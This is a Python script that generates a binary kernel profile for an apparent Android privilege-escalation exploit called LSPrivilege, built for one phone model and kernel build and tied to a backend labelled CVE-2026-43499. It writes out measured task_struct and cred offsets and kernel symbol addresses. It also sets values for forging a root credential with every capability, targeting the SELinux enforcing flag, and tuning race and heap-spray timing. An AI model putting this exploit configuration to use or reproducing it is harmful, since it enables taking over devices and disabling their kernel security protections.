#!/usr/bin/env python3
"""Generate an LSPrivilege PRIV1 v2 kernel profile for iQOO Neo5S (PD2154).

Kernel: 5.4.281-qgki-g00caa393cdd5, _text base 0xffffffc010080000.
All geometry below is measured, never guessed:
  * task_struct / cred offsets: pahole on the out-dev2-built kernelsu.ko
    (its DWARF matches the device: patched thread_info + sched.h padding).
  * symbol offsets: ghostlock/syms_all.txt (device kallsyms dump), relative to _text.
"""
import struct
import sys

MAGIC = 0x0D000721
VERSION = 2
FRONTEND_ROOT_CHILD = 1
BACKEND_CVE_2026_43499 = 1
ROUTE_SELECT_STACK = 2

TEXT = 0xFFFFFFC010080000
MASK = 0xFFFFFFFFFFFFFFFF


def rel(sym_static):
    return sym_static - TEXT


def u64(v):
    return struct.pack("<Q", v & MASK)


def entry(key, value):
    kb = key.encode()
    assert len(kb) < 256
    return bytes([len(kb)]) + kb + u64(value)


def section(name, entries):
    nb = name.encode()
    assert len(nb) < 256
    out = bytes([len(nb)]) + nb + struct.pack("<I", len(entries))
    for k, v in entries:
        out += entry(k, v)
    return out


def build():
    release = "5.4.281-qgki-g00caa393cdd5"

    meta = [
        ("kernel_major", 5),
        ("recommend_shizuku", 0),
        ("fallback_route", 0),
        ("safe_mode", 0),
    ]
    task = [
        ("prio", 0xB4),
        ("normal_prio", 0xBC),
        ("sched_task_group", 0x350),
        ("pi_lock", 0x91C),
        ("pi_waiters", 0x928),
        ("pi_top_task", 0x938),
        ("pi_blocked_on", 0x940),
        ("pid", 0x690),
        ("tgid", 0x694),
        ("atomic_flags", 0x658),
        ("real_cred", 0x840),
        ("cred", 0x848),
        ("comm", 0x858),
        ("tasks", 0x590),
        ("seccomp", 0x8F8),
    ]
    cred = [
        ("copy_size", 176),          # device cred is 0xb0 bytes (prepare_kernel_cred)
        ("usage_offset", 0),
        ("usage_value", 1),
        ("caps_offset", 40),         # cap_inheritable
        ("caps_count", 5),
        ("caps_value", MASK),        # -1 => all caps
        ("ref_count", 3),
        ("ref0_offset", 128),        # ->user
        ("ref1_offset", 136),        # ->user_ns
        ("ref2_offset", 144),        # ->group_info
        ("ref0_image", 0xFFFFFFC01293C578),  # root_user
        ("ref1_image", 0xFFFFFFC01293C328),  # init_user_ns
        ("ref2_image", 0xFFFFFFC01293D520),  # init_groups
    ]
    offset = [
        ("init_task", rel(0xFFFFFFC01292E200)),
        ("init_cred", rel(0xFFFFFFC01293D528)),
        ("empty_zero_page", rel(0xFFFFFFC012B19000)),
        ("root_task_group", rel(0xFFFFFFC012B2B450)),
        # struct selinux_state { bool disabled; bool enforcing; ... }
        # CONFIG_SECURITY_SELINUX_DEVELOP=y on this device => enforcing is at +1.
        ("selinux_enforcing", rel(0xFFFFFFC012B18000) + 1),
        ("selinux_blob_sizes", rel(0xFFFFFFC01222AB7C)),
        ("security_hook_heads", rel(0xFFFFFFC01222A500)),
        ("slide_nfulnl_logger", rel(0xFFFFFFC01283AAE0)),
        ("slide_loggers_0_1", rel(0xFFFFFFC012844A50)),
        ("slide_boot_id", rel(0xFFFFFFC01317CB01)),
    ]
    kernel = [
        ("kernelsnitch_collisions", 4),
        ("mm_struct_sz", 896),       # pahole -C mm_struct (out-dev2)
    ]
    exec_cpus = [("main", 0), ("consumer", 1)]
    exec_heap = [
        ("prepare_max_attempts", 4),
        ("prepare_timeout_ms", 240000),
        ("kernelsnitch_timeout_ms", 60000),
    ]
    exec_race = [
        ("route_wait_ms", 1000),
        ("route_done_timeout_ms", 300000),
        ("setup_settle_us", 50000),
        ("state_poll_interval_us", 1000),
    ]
    exec_stages = [
        ("w1_attempts", 15),
        ("w1_settle_us", 100000),
        ("w1_scratch_repair_attempts", 3),
        ("w2_attempts", 15),
        ("w2_settle_us", 100000),
        ("w3_chain_rounds", 3),
        ("w3_attempts", 6),
        ("w3_settle_us", 50000),
    ]
    exec_handoff = [
        ("pre_dispatch_settle_ms", 2000),
        ("module_poll_attempts", 30),
        ("module_poll_interval_ms", 100),
        ("enforce_poll_attempts", 200),
        ("enforce_poll_interval_ms", 100),
    ]
    exec_consumer = [("max_calls", 1), ("burst_calls", 1)]
    route_select = [
        ("waiter_shift", -2),        # HOCON value semantics; written as int64
        ("enter_delay_us", 50000),
        ("timeout_us", 200000),
    ]

    sections = [
        ("meta", meta),
        ("task_struct", task),
        ("cred", cred),
        ("offset", offset),
        ("kernel", kernel),
        ("execution.recommended_cpus", exec_cpus),
        ("execution.heap", exec_heap),
        ("execution.race", exec_race),
        ("execution.stages", exec_stages),
        ("execution.handoff", exec_handoff),
        ("execution.consumer", exec_consumer),
        ("route.select_stack", route_select),
    ]

    rb = release.encode()
    head = struct.pack("<IHHHHH2x", MAGIC, VERSION, FRONTEND_ROOT_CHILD,
                       BACKEND_CVE_2026_43499, ROUTE_SELECT_STACK, len(rb))
    body = rb + struct.pack("<H", len(sections))
    for name, entries in sections:
        body += section(name, entries)
    return head + body


if __name__ == "__main__":
    out = sys.argv[1] if len(sys.argv) > 1 else "lspriv-5.4.281.bin"
    data = build()
    with open(out, "wb") as fh:
        fh.write(data)
    print("wrote %s (%d bytes)" % (out, len(data)))
